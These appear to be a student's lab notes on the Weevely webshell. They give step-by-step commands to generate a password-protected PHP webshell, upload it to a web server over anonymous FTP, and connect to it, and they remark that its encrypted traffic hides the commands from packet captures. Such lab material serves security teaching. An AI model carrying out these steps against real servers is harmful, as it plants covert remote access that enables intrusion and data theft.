# Lab 8.1 - Weevely
> [[Tool Usage]] has additional help on how to use Weevely.

> This lab is primarily focused on exploring the stealthy webshell, Weevely. It is a tool built into Kali linux, and allows for simplified use and lets the user enter a command prompt rather than passing commands via a URL. Decoding the packet captures was a really interesting way to show the difference between the webshell we created last week vs. Weevly webshells, as the Weevely one encrypts the traffic so you cannot tell what is going on or what commands are being passed via a packet capture.
### Weevely
- First, make sure Weevely is installed. Can be installed with `sudo apt-get install weevely`
- Once installed, generate a weevely file with `weevely generate <password> <filename>.php`
- Now, you need to upload the php file via FTP to the web server. 
  - Start by using `ftp <address>` and log in. In our case, you can log in as `anonymous` with password `guest`. 
  - Navigate to `/upload`, and run `put <filename>.php` to upload the weevely file.
- Now exit the FTP server, and run `weevely http://<address>/upload/<filename>.php <password` to initiate the webshell.
---------------------------------------------------------